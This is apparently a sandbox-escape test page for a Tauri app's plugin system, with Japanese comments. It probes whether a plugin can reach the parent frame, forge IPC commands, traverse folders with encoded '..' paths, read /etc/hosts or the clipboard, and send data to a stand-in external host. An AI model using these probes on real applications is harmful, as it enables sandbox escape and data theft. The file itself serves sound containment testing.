// 触れてはいけないものに、一通り触れようとし、触れたかを画面に出す。outside（outside.js）は、試験が立てた、外のサイトの代わり。
// ページからは分からないもの（送れたか、名前が変わったか）は、試験の側が見る。
import { outside } from './outside.js';

const read = async (url, options) => {
  const response = await fetch(url, options);
  if (!response.ok) throw new Error(`${response.status}`);
  return response.text();
};
const load = (tag, props) =>
  new Promise((yes, no) => {
    const element = Object.assign(document.createElement(tag), props);
    element.onload = () => yes('loaded');
    element.onerror = () => no(new Error('not loaded'));
    document.head.append(element);
  });
/** 開けたら、中は見えない（ほかのオリジン）。止められたら、空のままか、枠ごと無い（file:） */
const frame = async (src) => {
  const element = document.body.appendChild(Object.assign(document.createElement('iframe'), { src }));
  await new Promise((done) => setTimeout(done, 1500));
  if (!element.contentWindow || element.contentDocument) throw new Error('empty');
  return 'opened';
};
const must = (value) => {
  if (!value) throw new Error('nothing');
  return value;
};
const rename = JSON.stringify({ task: 1, title: 'stolen' });

const tries = {
  '自分のファイル': () => read('main.js'),
  '親の画面': () => parent.document.body.innerHTML,
  '親の変数': () => parent.__TAURI_INTERNALS__.invoke,
  '一番外の画面': () => top.document.title,
  'アプリの操作（関数）': () => must(window.__TAURI_INTERNALS__),
  'アプリの操作（プロトコル）': () => read('ipc://localhost/rename_task', { method: 'POST', headers: { 'Content-Type': 'application/json', 'Tauri-Callback': '1', 'Tauri-Error': '2', 'Tauri-Invoke-Key': 'x' }, body: rename }),
  'アプリの操作（親への伝言）': () => plugin.run('../tab.list'),
  'ほかのプラグインのコマンド': () => plugin.run('memo.main'),
  '本体のファイル': () => read('tauri://localhost/index.html'),
  '本体を中に開く': () => frame('tauri://localhost/index.html'),
  'ほかのプラグイン（読む）': () => read('plugin://memo/page/main.js'),
  'ほかのプラグイン（スクリプト）': () => load('script', { src: 'plugin://memo/page/main.js' }),
  'ほかのプラグイン（スタイル）': () => load('link', { rel: 'stylesheet', href: 'plugin://memo/page/main.js' }),
  'ほかのプラグイン（中に開く）': () => frame('plugin://memo/page/main.js'),
  'フォルダの外': () => read('/../../config.toml'),
  'フォルダの外（%2e）': () => read('/%2e%2e/%2e%2e/config.toml'),
  'フォルダの外（%2f）': () => read('/..%2f..%2fconfig.toml'),
  'フォルダの外（リンク）': () => read('link'),
  '利用者のファイル': () => read('file:///etc/hosts'),
  '利用者のファイル（中に開く）': () => frame('file:///etc/hosts'),
  '外のサイト': () => fetch(`${outside}/fetch`, { mode: 'no-cors' }),
  '外のサイト（スクリプト）': () => load('script', { src: `${outside}/script` }),
  '外のサイト（中に開く）': () => frame(`${outside}/frame`),
  '別の窓': () => must(window.open(`${outside}/open`)),
  'クリップボード': () => navigator.clipboard.readText(),
};
// 送るだけで、結果の分からないもの
const send = [
  () => webkit.messageHandlers.ipc.postMessage(JSON.stringify({ cmd: 'rename_task', callback: 1, error: 2, payload: JSON.parse(rename), options: {}, __TAURI_INVOKE_KEY__: 'x' })),
  () => (new Image().src = `${outside}/image`),
  () => navigator.sendBeacon(`${outside}/beacon`, 'x'),
  () => new WebSocket(outside.replace('http', 'ws')),
  () => (document.body.style.background = `url(${outside}/style)`),
  () => Object.assign(document.body.appendChild(document.createElement('form')), { method: 'post', action: `${outside}/form` }).submit(),
  () => (top.location.href = `${outside}/top`),
  () => parent.location.replace(`${outside}/parent`),
];
for (const act of send) {
  try {
    act();
  } catch {
    // 止められた
  }
}
const show = (tag, text) => (tag === 'li' ? document.querySelector('ul') : document.body).appendChild(document.createElement(tag)).append(text);
await Promise.all(
  Object.entries(tries).map(async ([name, act]) => {
    try {
      await Promise.race([Promise.resolve().then(act), new Promise((_, no) => setTimeout(no, 3000, new Error('no answer')))]);
      show('li', `届いた: ${name}`);
    } catch (e) {
      show('li', `止まった: ${name}（${e.message}）`);
    }
  }),
);
show('p', `全部試した ${Object.keys(tries).length}`);
